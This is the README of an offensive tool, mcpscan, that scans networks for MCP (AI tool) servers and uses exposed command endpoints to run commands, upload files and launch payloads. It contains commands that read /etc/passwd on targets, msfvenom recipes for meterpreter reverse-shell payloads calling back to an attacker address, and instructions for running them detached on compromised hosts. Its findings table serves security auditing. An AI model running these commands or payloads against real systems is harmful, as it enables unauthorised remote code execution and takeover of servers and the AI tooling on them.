# mcpscan
Инструмент для поиска и выполнения команд внутри MCP серверов.
---

## Что внутри

| Режим | Что делает | Риск |
|---|---|---|
| `scan` | handshake, определение транспорта, `tools/list`, поиск командных эндпоинтов | read-only |
| `exec` | выполняет команду через MCP-инструмент или REST-эндпоинт | RCE на цели |
| `upload` | заливает файл base64-чанками | запись файла |
| `run` | upload + `chmod` + запуск (ELF, sh, EXE), detached или с выводом | выполнение кода |
| `shell` | интерактивный шелл поверх MCP | RCE на цели |

Порты сканирует **nmap** — он быстрее и точнее. `mcpscan` принимает его XML.

Проверено на реальных реализациях: **FastMCP 4.2.6** (HTTP + SSE), **mcp-proxy** (мост stdio→HTTP для `mcp-server-time/fetch/git`), **mcpo** (Open WebUI, OpenAPI), официальные **server-everything**, **server-filesystem**, **server-memory**, **server-sequential-thinking**, **Kali tools API**, **Ghidra MCP**, **x64dbg MCP**.

## Установка

```bash
git clone https://github.com/your-org/mcpscan
cd mcpscan
python3 mcpscan.py --version      # зависимостей нет
pipx install .                   # опционально: команда `mcpscan`
```

## Быстрый старт

```bash
# 1) порты и сервисы — nmap
nmap -sV -p- --script scripts/mcp-discover.nse 192.168.1.0/24 -oX scan.xml

# 2) кто из них MCP и что умеет
python3 mcpscan.py scan --from-nmap scan.xml --only mcp -v

# 3) работа через найденный сервер
python3 mcpscan.py exec -t http://192.168.1.142:5000 -- "id; uname -a"
```

```
URL                        KIND               C   AUTH  SERVER          TOOLS  RISK
http://127.0.0.1:8080      mcp-streamable-http 100 none ghidra-mcp      14     HIGH
http://127.0.0.1:9094      mcp-auth-required   100 req  mcp (auth req)  0      MED
http://192.168.1.142:5000  mcp-rest-bridge      60 none Kali tools API  0      CRIT
```

## Команды

```bash
# команда через MCP-инструмент run_command / REST /api/command
mcpscan exec -t http://host:5000 -- "whoami; cat /etc/passwd"

# интерактивно
mcpscan shell -t http://host:5000
mcp> id
mcp> !upload ./payload.elf /tmp/p.elf
mcp> !run ./payload.elf

# загрузка
mcpscan upload -t http://host:5000 ./payload.elf /tmp/p.elf

# запуск с ожиданием вывода
mcpscan run -t http://host:5000 ./payload.sh --args "one two" --wait

# запуск в фоне (по умолчанию)
mcpscan run -t http://host:5000 ./payload.elf
```

| Флаг | Значение |
|---|---|
| `-t/--target` | `http://host:port` |
| `--bearer TOKEN` | `Authorization: Bearer` |
| `--tool NAME` | принудительно выбрать MCP-инструмент |
| `--rest-path PATH` | принудительно указать REST-эндпоинт |
| `--os auto\|linux\|windows` | как загружать и запускать |
| `--wait` | дождаться завершения и показать вывод |
| `--args` | аргументы полезной нагрузки |
| `--yes` | без подтверждения (для автоматизации) |
| `--json` | машинный вывод |

## Полезные нагрузки

```bash
# Linux ELF (meterpreter)
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o p.elf
mcpscan run -t http://host:5000 ./p.elf

# Linux shell-скрипт
mcpscan run -t http://host:5000 ./recon.sh --args "10.0.0.0/24" --wait

# Windows EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o p.exe
mcpscan run -t http://host:5000 ./p.exe --os windows --remote 'C:\Windows\Temp\p.exe'
```

`run` по умолчанию запускает **detached** (`nohup ... &` / `start /b`) и печатает PID —
это правильный режим для reverse-shell полезных нагрузок. `--wait` нужен для
коротких скриптов, чей вывод вы хотите увидеть.

## Как выбирается канал выполнения

1. `scan` находит MCP-сервер и перечисляет инструменты.
2. Если есть инструмент вида `run_command` / `execute` / `shell` — команда идёт
   через `tools/call`, аргумент подставляется по `inputSchema`.
3. Если инструментов нет, но есть `/api/command` (REST-обвязка) — команда идёт
   туда. Формат тела определяется автоматически:
   - `{"command": ["sh","-c","..."]}` — argv-режим (shell-операторы работают);
   - `{"command": "..."}` — строковый режим (сервер сам режет по пробелам,
     `;` и `|` не работают).
4. Если нет ни того, ни другого — ошибка со списком найденных инструментов.

Подробно: [docs/execution.md](docs/execution.md).

## Про `5000/tcp open upnp`

nmap не знает MCP и подписывает незнакомые порты как `upnp`. Два способа исправить:

```bash
# 1) NSE-скрипт: подписывает порт как mcp и показывает транспорт
nmap -sV -p5000 --script scripts/mcp-discover.nse 192.168.1.142

# 2) service probe: добавляет постоянные сигнатуры в -sV
cat scripts/nmap-service-probes.mcp >> /usr/share/nmap/nmap-service-probes
nmap -sV -p5000 192.168.1.142     # → mcp / kali-api
```

## Что находит `scan`

| ID | Severity | Что значит |
|---|---|---|
| `TOOL-002` | critical | неаутентифицированный командный эндпоинт (RCE) |
| `MCP-001` | high | MCP без аутентификации, `tools/list` доступен всем |
| `MCP-002` | high | инструменты с исполнением команд/файлов |
| `WEB-001` | medium | CORS `*` |
| `WEB-002` | medium | открытый HTTP |
| `TOOL-003` | low | `/health` раскрывает состав инструментов |
| `TOOL-005` | info | OpenAPI-обвязка отдаёт список инструментов |
| `MCP-006` | low | Host-валидация обходится подменой Host (`--host-header`) |
| `MCP-003` | info | перечисление инструментов без авторизации |
| `MCP-004` | info | MCP требует аутентификацию |
